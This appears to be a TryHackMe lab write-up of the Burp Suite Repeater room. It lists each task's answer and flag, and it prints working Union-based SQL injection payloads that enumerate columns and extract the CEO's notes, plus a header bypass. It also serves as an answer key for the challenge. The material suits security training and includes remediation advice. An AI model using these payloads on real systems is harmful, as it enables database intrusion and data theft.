# TryHackMe: Burp Suite - Repeater Room Writeup

## 1. Room Name & Difficulty
- **Room Name:** Burp Suite: Repeater
- **Difficulty:** Easy
- **Platform:** TryHackMe

## 2. Objective
To learn how to use the Burp Suite Repeater module effectively. This includes capturing requests, modifying them, analyzing responses, using the Inspector, and exploiting a real-world SQL Injection vulnerability to retrieve a flag.

## 3. Vulnerability Explanation (Room Focus)
While this is a tool-training room, it culminates in exploiting a **Union-based SQL Injection** vulnerability. The application fails to sanitize user input in the `/about/[ID]` endpoint, allowing an attacker to manipulate the SQL query and extract sensitive data (like CEO notes) directly from the database.

## 4. Room Walkthrough & Tasks

### Task 1: Introduction
- **Action:** Started the AttackBox and the target Lab Machine. 
- **Answer:** No answer needed.

### Task 2: What is Repeater?
- **Concept:** Repeater allows us to modify and resend intercepted requests to a target. It is useful for manual testing.
- **Answer:** Which sections gives us a more intuitive control over our requests? -> **Inspector**

### Task 3: Basic Usage
- **Concept:** Captured a request in the Proxy module and sent it to Repeater using `Ctrl + R` (or right-click -> Send to Repeater). Modified the `Connection` header from `close` to `open` to test the response.
- **Answer:** Which view will populate when sending a request from the Proxy module to Repeater? -> **Request**

### Task 4: Message Analysis Toolbar
- **Concept:** The Response view has four main display options: Pretty, Raw, Hex, and Render. 
- **Answer:** Which option allows us to visualize the page as it would appear in a web browser? -> **Render**

### Task 5: Inspector
- **Concept:** The Inspector provides a visually organized breakdown of the request and response, allowing modifications without touching the raw text.
- **Answer:** Which section in Inspector is specific to POST requests? -> **Body Parameters**

### Task 6: Practical Example
- **Action:** Added a custom header to the request to bypass a check.
- **Payload/Header added:** `FlagAuthorised: True`
- **Answer (Flag):** `THM{Yzg2MWI2ZDhlYzdlNGFiZTUzZTIzMzVl}`

### Task 7: Challenge
- **Action:** Navigated to `/products/`, clicked a product, and sent the request to Repeater. The endpoint was `/products/3`. The challenge was to cause a "500 Internal Server Error" by changing the number to an extreme input.
- **Exploit:** Modified the endpoint to `/products/999999999999999` (or similar invalid integer) and sent the request.
- **Answer (Flag):** `THM{N2MzMzFhMTA1MmZiYjA2YWQ4M2ZmZzhh}`

### Task 8: Extra-mile Challenge (SQL Injection)
- **Objective:** Use Union SQL Injection on `/about/ID` to retrieve the CEO's notes.
- **Step 1:** Send `/about/2` to Repeater. 
- **Step 2:** Add a single quote (`'`) to cause an error: `/about/2'`. The verbose error message revealed the table name (`people`) and columns (`firstName`, `lastName`, `pfflink`, `role`, `bio`).
- **Step 3:** Use a Union query to enumerate all columns. We changed the ID to `0` to ignore the original query:
  `GET /about/0 UNION ALL SELECT group_concat(column_name),null,null,null,null FROM information_schema.columns WHERE table_name="people"`
  *Result discovered:* The table `people` has 8 columns, and the target column is `notes`. The CEO's ID is `1`.
- **Step 4:** Craft the final payload to extract the flag from the `notes` column where `id = 1`:
  `GET /about/0 UNION ALL SELECT notes,null,null,null,null FROM people WHERE id = 1`
- **Answer (Flag):** `THM{ZGE3OTUyZGMyMzkwNjJmZjg3Mzk1NjJh}`

### Task 9: Conclusion
- **Action:** Room completed successfully.
- **Answer:** I can use Burp Suite Repeater! -> No answer needed.

## 5. Impact
The SQL Injection vulnerability demonstrated in Task 8 allows an attacker to read arbitrary data from the database. In a real-world scenario, this could lead to the exposure of user credentials, personal information, or sensitive business data, ultimately leading to data breaches or complete system compromise.

## 6. Remediation
- **Parameterized Queries:** Use prepared statements with parameterized queries to prevent SQL Injection.
- **Input Validation:** Ensure all user inputs are strictly validated (e.g., ensuring IDs are strictly integers).
- **Error Handling:** Configure the server to show generic error messages to the user. Verbose errors (like the one that revealed the table schema) should never be exposed in a production environment.

## 7. Screenshot

<img width="1312" height="877" alt="Screenshot 2026-12-03 223933" src="https://github.com/user-attachments/assets/713f9cde-96ef-4b3a-bff7-274f1b82d4d8" />

<img width="1272" height="542" alt="Screenshot 2026-12-03 224208" src="https://github.com/user-attachments/assets/ebc3db07-ec8a-44ec-9fcd-11e768d3ece9" />
<img width="1205" height="428" alt="Screenshot 2026-12-03 224355" src="https://github.com/user-attachments/assets/526531c9-4794-49e2-b1a8-c22bba5cb937" />




















*(Insert your screenshot here showing "Room completed: 100%" and the final flag)*
